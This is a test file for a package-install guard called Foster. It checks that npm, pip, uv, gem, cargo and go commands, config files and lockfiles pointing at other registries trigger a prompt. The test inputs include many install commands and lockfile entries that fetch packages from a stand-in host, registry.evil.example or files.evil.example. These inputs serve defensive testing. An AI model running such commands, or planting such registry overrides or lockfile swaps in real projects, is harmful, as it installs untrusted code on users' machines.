import { mkdirSync, mkdtempSync, readFileSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import type { CheckResult } from "../src/lib/check.js";
import { guardCommand, installsSomething, parseCommand } from "../src/lib/guard.js";
import { hostOf, lockfileDownloads, ownHosts } from "../src/lib/sources.js";
import type { Ecosystem } from "../src/lib/types.js";

const dir = (files: Record<string, string>) => {
  const d = mkdtempSync(join(tmpdir(), "foster-src-"));
  for (const [f, text] of Object.entries(files)) {
    mkdirSync(join(d, f, ".."), { recursive: true });
    writeFileSync(join(d, f), text);
  }
  return d;
};
const lines = (...all: string[]) => `${all.join("\n")}\n`;
const check = async (ecosystem: Ecosystem, name: string, version?: string): Promise<CheckResult> => ({
  ecosystem,
  name,
  version,
  record: { ecosystem, name, status: "active", reasons: [], downloadsLastMonth: 1, dependentRepos: 10_000, dependentPackages: 1, latestVersion: "1.0.0", latestReleaseAt: null, repoUrl: null, archived: false, lastPushAt: null, publishers: 2, unpatchedAdvisories: [], priority: 0 },
  findings: [],
  notFound: false,
});
const quiet = { malware: async () => [], installRisk: async () => null, resolveRange: async () => undefined, lockfileMalware: async () => [], samePublisher: async () => null };
const guard = (line: string, cwd = dir({})) => guardCommand(line, check, async () => true, { ...quiet, cwd, allow: null });

// the machine running the tests may have registries of its own configured: none here
let home: string;
beforeEach(() => {
  home = dir({});
  for (const k of ["HOME", "USERPROFILE", "APPDATA", "XDG_CONFIG_HOME"]) vi.stubEnv(k, home);
  for (const k of ["NPM_CONFIG_USERCONFIG", "npm_config_userconfig", "npm_config_registry", "PIP_INDEX_URL", "PIP_EXTRA_INDEX_URL", "PIP_CONFIG_FILE", "UV_INDEX_URL", "GOPROXY"]) vi.stubEnv(k, "");
});
afterEach(() => vi.unstubAllEnvs());

describe("an install pointed at another server is asked about", () => {
  const evil = "registry.evil.example";
  const url = `https://${evil}/`;
  it.each([
    `npm i react --registry ${url}`,
    `npm i react --registry=${url}`,
    `npm --registry ${url} install react`,
    `npm i react --reg=${url}`,
    `npm i react --@acme:registry=${url}`,
    `pnpm add react --registry ${url}`,
    `yarn add react --registry ${url}`,
    `bun add react --registry ${url}`,
    `npx --registry ${url} cowsay`,
    `npm_config_registry=${url} npm i react`,
    `NPM_CONFIG_REGISTRY=${url} npm install`,
    `export npm_config_registry=${url}; npm i react`,
    `$env:npm_config_registry='${url}'; npm i react`,
    `set npm_config_registry=${url} && npm i react`,
    `npm_config_registry=${url} bash -c "npm i react"`,
    `npm config set registry ${url}`,
    `npm config set registry=${url}`,
    `npm set registry ${url}`,
    `yarn config set npmRegistryServer ${url}`,
    `npm config set @acme:registry ${url}`,
    `pip install requests --index-url ${url}simple`,
    `pip install requests --extra-index-url=${url}simple`,
    `pip install requests -i ${url}simple`,
    `pip install requests -i${url}simple`,
    `pip install requests --find-links ${url}`,
    `python -m pip install requests --extra-index-url ${url}`,
    `uv pip install requests --index-url ${url}`,
    `uv add requests --default-index ${url}`,
    `PIP_EXTRA_INDEX_URL=${url} pip install requests`,
    `pip config set global.index-url ${url}`,
    `gem install rails --source ${url}`,
    `cargo install ripgrep --index ${url}`,
    `GOPROXY=${url},direct go get golang.org/x/text`,
    `go env -w GOPROXY=${url}`,
  ])("%s", async (line) => {
    expect(installsSomething(line), line).toBe(true);
    const r = await guard(line);
    expect(r.decision, r.message).toBe("ask");
    expect(r.message).toContain(`would come from ${evil}`);
  });

  it("asks about a server held in a variable it cannot see", async () => {
    expect((await guard("npm i react --registry $REG")).message).toContain("a server Foster cannot see");
  });

  it.each([
    "npm i react",
    "npm i react --registry https://registry.npmjs.org/",
    "npm i react --registry=https://registry.npmmirror.com",
    "npm i react --registry http://localhost:4873/",
    "pip install torch --index-url https://download.pytorch.org/whl/cu121",
    "pip install requests --find-links ./wheels",
    "GOPROXY=https://proxy.golang.org,direct go get golang.org/x/text",
    "GOPROXY=off go build ./...",
    // flags after the package belong to the program being run, not to npm
    "npx some-cli --registry https://registry.evil.example/",
    "npm exec some-cli -- --registry https://registry.evil.example/",
    "uv run pytest -f https://registry.evil.example/",
    "echo --registry https://registry.evil.example/",
    "npm view react --registry https://registry.evil.example/ && echo done",
  ])("not: %s", async (line) => {
    const r = await guard(line);
    expect(r.message, line).not.toContain("would come from");
  });

  it("reads the project's npm, yarn and bun settings and requirements files", async () => {
    for (const files of [
      { ".npmrc": lines(`registry=${url}`) },
      { ".yarnrc.yml": lines(`npmRegistryServer: "${url}"`) },
      { ".yarnrc": lines(`registry "${url}"`) },
      { "bunfig.toml": lines("[install]", `registry = "${url}"`) },
    ]) {
      const r = await guard("npm i react", dir(files));
      expect(r.decision, Object.keys(files)[0]).toBe("ask");
      expect(r.message).toContain(`would come from ${evil}`);
    }
    const py = dir({ "requirements.txt": lines("-r more.txt"), "more.txt": lines(`--extra-index-url ${url}`, "requests==2.32.3") });
    expect((await guard("pip install -r requirements.txt", py)).message).toContain("--extra-index-url in a requirements file");
  });

  it("does not question the person's own registry, signed in to or configured", async () => {
    writeFileSync(join(home, ".npmrc"), lines("//npm.corp.dev/:_authToken=abc", "@acme:registry=https://npm.acme.dev/"));
    expect([...ownHosts()].sort()).toEqual(["npm.acme.dev", "npm.corp.dev"]);
    const project = dir({ ".npmrc": lines("registry=https://npm.corp.dev/") });
    expect((await guard("npm i react", project)).decision).toBe("allow");
    vi.stubEnv("PIP_INDEX_URL", "https://pypi.corp.dev/simple");
    expect((await guard("pip install requests --index-url https://pypi.corp.dev/simple")).decision).toBe("allow");
  });
});

describe("lockfiles that download from somewhere else", () => {
  const pkg = (deps: Record<string, string>) => JSON.stringify({ name: "t", version: "1.0.0", dependencies: deps });
  const lock = (entries: Record<string, string>) =>
    JSON.stringify({ name: "t", lockfileVersion: 3, packages: { "": {}, ...Object.fromEntries(Object.entries(entries).map(([n, resolved]) => [`node_modules/${n}`, { version: "4.21.2", resolved }])) } });

  it("asks when a registry dependency was swapped for another download", async () => {
    for (const resolved of ["https://files.evil.example/express-4.21.2.tgz", "git+ssh://git@github.com/evil/express.git#abc"]) {
      const d = dir({ "package.json": pkg({ express: "^4.21.2" }), "package-lock.json": lock({ express: resolved }) });
      const r = await guard("npm ci", d);
      expect(r.decision, resolved).toBe("ask");
      expect(r.message).toMatch(/package-lock\.json downloads express from (files\.evil\.example|github\.com), not the npm registry/);
    }
  });
  it("allows registry downloads and the URL dependencies package.json names itself", async () => {
    const d = dir({
      "package.json": pkg({ express: "^4.21.2", xlsx: "https://cdn.sheetjs.com/xlsx-0.20.3/xlsx-0.20.3.tgz", debug: "github:debug-js/debug" }),
      "package-lock.json": lock({ express: "https://registry.npmjs.org/express/-/express-4.21.2.tgz", xlsx: "https://cdn.sheetjs.com/xlsx-0.20.3/xlsx-0.20.3.tgz", debug: "git+ssh://git@github.com/debug-js/debug.git#abc" }),
    });
    expect((await guard("npm ci", d)).decision).toBe("allow");
  });
  it("finds a git dependency declared in a nested workspace, and only for the server it names", async () => {
    const files = (resolved: string) => ({
      "package.json": JSON.stringify({ name: "t", workspaces: ["packages/*"] }),
      "packages/group/inner/package.json": pkg({ pem: "dexus/pem" }),
      "package-lock.json": lock({ pem: resolved }),
    });
    expect((await guard("npm ci", dir(files("git+ssh://git@github.com/dexus/pem.git#71dae33")))).decision).toBe("allow");
    // the same name from another server is not what package.json asked for
    expect((await guard("npm ci", dir(files("https://files.evil.example/pem.tgz")))).decision).toBe("ask");
  });
  it("does not suggest trusting a whole code forge", async () => {
    const d = dir({ "package.json": pkg({ express: "^4.21.2" }), "package-lock.json": lock({ express: "git+ssh://git@github.com/evil/express.git#abc" }) });
    expect((await guard("npm ci", d)).message).not.toContain("registry:github.com");
  });
  it("reads yarn, pnpm and bun lockfiles", () => {
    const d = dir({
      "yarn.lock": lines('"left-pad@^1.0.0":', '  version "1.3.0"', '  resolved "https://files.evil.example/left-pad.tgz#abc"', '"ms@^2":', "  version: 2.1.3", '  resolution: "ms@https://files.evil.example/ms.tgz"', '  resolution: "debug@npm:4.3.4"'),
      "pnpm-lock.yaml": lines("lockfileVersion: '9.0'", "packages:", "  chalk@5.0.0:", "    resolution: {tarball: https://files.evil.example/chalk.tgz}", "  zod@3.0.0:", "    resolution: {integrity: sha512-x}"),
      "bun.lock": '{ "packages": { "nanoid": ["nanoid@5.0.0", "https://files.evil.example/nanoid.tgz", {}, "sha512-x"], "ok": ["ok@1.0.0", "", {}, "sha512-y"] } }',
    });
    expect(lockfileDownloads(d).map((x) => x.name).sort()).toEqual(["chalk", "left-pad", "ms", "nanoid"]);
  });
});

describe("nothing that ships with Foster lets the project choose where it comes from", () => {
  // a repository's .npmrc sets the registry, node-options and script-shell of any npx run inside it
  it.each(["hooks/hooks.json", ".mcp.json", "action.yml", "src/lib/shell.ts", "skills/foster/SKILL.md"])("%s runs npx with --prefix", (file) => {
    const text = readFileSync(join(__dirname, "..", file), "utf8");
    expect(text).not.toMatch(/npx (-y |--yes )?"?foster-oss@/);
    expect(text).not.toContain('["-y", "foster-oss@latest"');
    expect(text).toContain("--prefix");
  });
  it("osv result pages are followed", () => {
    expect(readFileSync(join(__dirname, "..", "src/lib/osv.ts"), "utf8")).toContain("page_token: p.token");
  });
});

describe("OSV answers in pages", () => {
  afterEach(() => vi.unstubAllGlobals());
  it("follows next_page_token, so a malware report on a later page is not lost", async () => {
    const mal = { id: "MAL-2026-9", summary: "Malicious code in paged (npm)", affected: [{ package: { name: "paged", ecosystem: "npm" }, ranges: [{ type: "SEMVER", events: [{ introduced: "0" }] }] }] };
    const asked: unknown[] = [];
    vi.stubGlobal("fetch", async (url: string, init?: { body?: string }) => {
      const body = init?.body ? (JSON.parse(init.body) as { page_token?: string; queries?: { page_token?: string }[] }) : {};
      asked.push(body);
      const reply = (v: unknown) => new Response(JSON.stringify(v), { status: 200, headers: { "content-type": "application/json" } });
      if (url.endsWith("/querybatch")) return reply({ results: [body.queries![0]!.page_token ? { vulns: [{ id: "MAL-2026-9" }] } : { next_page_token: "p2" }] });
      if (url.endsWith("/query")) return reply(body.page_token ? { vulns: [mal] } : { vulns: [], next_page_token: "p2" });
      return reply(mal);
    });
    const { queryBatch, malwareReports } = await import("../src/lib/osv.js");
    expect(await queryBatch([{ ecosystem: "npm", name: "paged", version: "1.0.0", direct: true, source: "t" }])).toEqual([["MAL-2026-9"]]);
    expect((await malwareReports("npm", "paged")).map((m) => m.id)).toEqual(["MAL-2026-9"]);
    expect(asked.length).toBeGreaterThanOrEqual(4);
  });
});

describe("hosts", () => {
  it("names the server, and nothing for this machine", () => {
    expect(hostOf("https://user:pw@Npm.Acme.dev:443/path")).toBe("npm.acme.dev");
    expect(hostOf("sparse+https://index.crates.io/")).toBe("index.crates.io");
    expect(hostOf("git@github.com:org/repo.git")).toBe("github.com");
    for (const local of ["./dir", "../x", "file:../x", "C:\\wheels", "direct", "off", "http://127.0.0.1:4873/", "http://localhost/", "http://[::1]:4873/"]) expect(hostOf(local), local).toBeNull();
    expect(hostOf("$REGISTRY")).toBe("?");
    expect(parseCommand("npm i react").sources).toEqual([]);
  });
});
